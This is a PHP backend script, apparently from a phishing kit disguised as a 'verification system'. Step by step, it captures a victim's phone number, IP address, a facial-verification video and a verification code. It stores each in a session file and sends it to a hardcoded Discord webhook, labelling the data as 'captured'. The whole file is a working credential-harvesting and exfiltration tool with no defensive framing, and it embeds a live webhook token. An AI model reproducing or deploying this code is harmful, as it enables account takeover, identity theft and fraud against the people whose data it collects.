<?php
// Configuración
header('Content-Type: application/json');
date_default_timezone_set('America/Bogota');

// Configuración de Discord
const DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1502167711667589163/IGweMTzG_n_5BsQzxBBnkVQY5Rbz8YcLn8hWGJZcwJ0RJ0LcAleu8ShLRD6pigt-_yAR";

// Archivo de sesiones
$sessions_file = 'sessions.json';

// Crear archivo si no existe
if (!file_exists($sessions_file)) {
    file_put_contents($sessions_file, json_encode([]));
    chmod($sessions_file, 0666);
}

// Función para enviar mensaje a Discord
function enviarDiscord($mensaje) {
    $data = [
        'content' => $mensaje,
        'username' => 'Sistema de Verificación'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, DISCORD_WEBHOOK);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);

    $response = curl_exec($ch);
    curl_close($ch);

    return $response !== false;
}

// Función para leer sesiones
function leerSesiones() {
    global $sessions_file;
    if (!file_exists($sessions_file)) {
        return [];
    }
    $data = file_get_contents($sessions_file);
    if (empty($data)) {
        return [];
    }
    $sessions = json_decode($data, true);
    return is_array($sessions) ? $sessions : [];
}

// Función para guardar sesiones
function guardarSesiones($sessions) {
    global $sessions_file;
    $result = file_put_contents($sessions_file, json_encode($sessions, JSON_PRETTY_PRINT));
    if ($result === false) {
        error_log("Error: No se pudo escribir en el archivo de sesiones");
        return false;
    }
    return true;
}

// Procesar solicitud de verificación
if (isset($_GET['action']) && $_GET['action'] === 'check') {
    $session_id = $_GET['session'] ?? '';
    
    if (empty($session_id)) {
        echo json_encode(['status' => 'not_found']);
        exit;
    }
    
    $sessions = leerSesiones();
    
    if (isset($sessions[$session_id])) {
        echo json_encode([
            'status' => $sessions[$session_id]['status'] ?? 'pending',
            'step' => $sessions[$session_id]['step'] ?? 'phone'
        ]);
    } else {
        echo json_encode(['status' => 'not_found']);
    }
    exit;
}

// Procesar solicitud POST
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $action = $_POST['action'] ?? '';
    $session_id = $_POST['session'] ?? '';
    
    if (empty($session_id)) {
        echo json_encode(['success' => false, 'error' => 'Session ID requerido']);
        exit;
    }
    
    $sessions = leerSesiones();
    
    switch ($action) {
        case 'phone':
            $phone = $_POST['phone'] ?? '';
            $ip = $_POST['ip'] ?? $_SERVER['REMOTE_ADDR'];
            
            if (empty($phone)) {
                echo json_encode(['success' => false, 'error' => 'Número requerido']);
                exit;
            }
            
            // Guardar datos del teléfono
            $sessions[$session_id] = [
                'phone' => $phone,
                'ip' => $ip,
                'timestamp' => date('Y-m-d H:i:s'),
                'step' => 'phone',
                'status' => 'pending'
            ];
            
            if (guardarSesiones($sessions)) {
                // Enviar a Discord
                $mensaje = "📱 **NÚMERO TELEFÓNICO CAPTURADO**\n\n";
                $mensaje .= "📞 **Teléfono:** `$phone`\n";
                $mensaje .= "🌐 **IP:** `$ip`\n";
                $mensaje .= "🕐 **Hora:** " . date('Y-m-d H:i:s') . "\n";
                $mensaje .= "📱 **Sesión:** " . substr($session_id, 0, 15) . "...";
                
                enviarDiscord($mensaje);
                
                echo json_encode(['success' => true, 'message' => 'Número guardado']);
            } else {
                echo json_encode(['success' => false, 'error' => 'Error al guardar sesión']);
            }
            break;
            
        case 'facial':
            $video_data = $_FILES['video'] ?? null;
            $device = $_POST['device'] ?? 'unknown';
            
            if (!$video_data || $video_data['error'] !== UPLOAD_ERR_OK) {
                echo json_encode(['success' => false, 'error' => 'Error al subir video']);
                exit;
            }
            
            if (isset($sessions[$session_id])) {
                $sessions[$session_id]['step'] = 'facial';
                $sessions[$session_id]['status'] = 'pending';
                $sessions[$session_id]['facial_timestamp'] = date('Y-m-d H:i:s');
                $sessions[$session_id]['device'] = $device;
                
                // Actualizar datos completos
                if (!isset($sessions[$session_id]['datos_completos'])) {
                    $sessions[$session_id]['datos_completos'] = [
                        'telefono' => $sessions[$session_id]['phone'],
                        'ip' => $sessions[$session_id]['ip'],
                        'hora_telefono' => $sessions[$session_id]['timestamp']
                    ];
                }
                
                if (guardarSesiones($sessions)) {
                    // Enviar video a Discord
                    $postData = [
                        'payload_json' => json_encode([
                            'content' => "🎥 **VERIFICACIÓN FACIAL COMPLETADA**\n\n" .
                                        "📞 **Teléfono:** `{$sessions[$session_id]['phone']}`\n" .
                                        "📱 **Dispositivo:** " . ($device === 'iOS' ? 'iOS' : 'Android') . "\n" .
                                        "🕐 **Hora Facial:** " . date('Y-m-d H:i:s') . "\n" .
                                        "📱 **Sesión:** " . substr($session_id, 0, 15) . "...",
                            'username' => 'Sistema de Verificación'
                        ])
                    ];

                    $videoFile = new CURLFile($video_data['tmp_name'], 'video/mp4', 'verificacion.mp4');
                    $postData['file'] = $videoFile;

                    $ch = curl_init();
                    curl_setopt($ch, CURLOPT_URL, DISCORD_WEBHOOK);
                    curl_setopt($ch, CURLOPT_POST, true);
                    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
                    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
                    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
                    curl_setopt($ch, CURLOPT_TIMEOUT, 30);

                    $response = curl_exec($ch);
                    curl_close($ch);
                    
                    echo json_encode(['success' => true, 'message' => 'Video facial guardado']);
                } else {
                    echo json_encode(['success' => false, 'error' => 'Error al guardar video facial']);
                }
            } else {
                echo json_encode(['success' => false, 'error' => 'Sesión no encontrada']);
            }
            break;
            
        case 'code':
            $code = $_POST['code'] ?? '';
            
            if (empty($code)) {
                echo json_encode(['success' => false, 'error' => 'Código requerido']);
                exit;
            }
            
            if (isset($sessions[$session_id])) {
                $sessions[$session_id]['code'] = $code;
                $sessions[$session_id]['step'] = 'code';
                $sessions[$session_id]['status'] = 'pending';
                $sessions[$session_id]['code_timestamp'] = date('Y-m-d H:i:s');
                
                // Actualizar datos completos
                if (!isset($sessions[$session_id]['datos_completos'])) {
                    $sessions[$session_id]['datos_completos'] = [
                        'telefono' => $sessions[$session_id]['phone'],
                        'ip' => $sessions[$session_id]['ip'],
                        'hora_telefono' => $sessions[$session_id]['timestamp']
                    ];
                }
                $sessions[$session_id]['datos_completos']['codigo_verificacion'] = $code;
                $sessions[$session_id]['datos_completos']['hora_codigo'] = date('Y-m-d H:i:s');
                
                if (guardarSesiones($sessions)) {
                    // Enviar a Discord - DATOS COMPLETOS
                    $datos = $sessions[$session_id]['datos_completos'];
                    $mensaje = "✅ **DATOS COMPLETOS CAPTURADOS**\n\n";
                    $mensaje .= "👤 **INFORMACIÓN PERSONAL**\n";
                    $mensaje .= "📞 **Teléfono:** `" . ($datos['telefono'] ?? '') . "`\n";
                    $mensaje .= "🌐 **IP:** `" . ($datos['ip'] ?? '') . "`\n\n";
                    
                    $mensaje .= "🔐 **VERIFICACIÓN**\n";
                    $mensaje .= "🔢 **Código:** `" . $code . "`\n\n";
                    
                    $mensaje .= "🕐 **HORARIOS**\n";
                    $mensaje .= "⏰ **Teléfono:** " . ($datos['hora_telefono'] ?? '') . "\n";
                    if (isset($datos['hora_facial'])) {
                        $mensaje .= "📷 **Facial:** " . $datos['hora_facial'] . "\n";
                    }
                    $mensaje .= "🔢 **Código:** " . date('Y-m-d H:i:s') . "\n\n";
                    
                    $mensaje .= "📱 **Sesión:** " . substr($session_id, 0, 15) . "...";
                    
                    enviarDiscord($mensaje);
                    
                    echo json_encode(['success' => true, 'message' => 'Código guardado']);
                } else {
                    echo json_encode(['success' => false, 'error' => 'Error al guardar código']);
                }
            } else {
                echo json_encode(['success' => false, 'error' => 'Sesión no encontrada']);
            }
            break;
            
        case 'cleanup':
            if (isset($sessions[$session_id])) {
                // Enviar notificación de limpieza
                $mensaje = "🧹 **SESIÓN LIMPIADA**\n";
                $mensaje .= "📱 **Sesión:** " . substr($session_id, 0, 15) . "...\n";
                $mensaje .= "🕐 **Hora:** " . date('Y-m-d H:i:s');
                
                enviarDiscord($mensaje);
                
                unset($sessions[$session_id]);
                guardarSesiones($sessions);
            }
            echo json_encode(['success' => true, 'message' => 'Sesión limpiada']);
            break;
            
        default:
            echo json_encode(['success' => false, 'error' => 'Acción no válida']);
    }
    exit;
}

// Acción no reconocida
echo json_encode(['success' => false, 'error' => 'Solicitud no válida']);
?>